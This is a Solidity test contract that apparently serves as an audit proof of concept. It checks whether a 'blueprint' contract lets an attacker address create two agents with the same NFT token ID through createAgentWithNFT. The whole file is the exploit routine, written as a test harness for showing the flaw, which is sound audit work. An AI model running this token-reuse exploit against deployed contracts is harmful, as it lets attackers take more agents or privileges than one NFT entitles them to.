// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        address attacker = address(0xA11CE);
        _attacker(attacker);

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory prop = "proposal";
        string memory url = "https://example.com";

        vm.startPrank(attacker);
        bool ok1;
        bool ok2;
        try blueprint.createAgentWithNFT(pid1, prop, address(0), url, 1) returns (bytes32) {
            ok1 = true;
        } catch {
            ok1 = false;
        }
        try blueprint.createAgentWithNFT(pid2, prop, address(0), url, 1) returns (bytes32) {
            ok2 = true;
        } catch {
            ok2 = false;
        }
        vm.stopPrank();

        assertTrue(ok1, "first createAgentWithNFT failed");
        assertTrue(ok2, "second createAgentWithNFT with same tokenId reverted (no vuln)");
    }
}
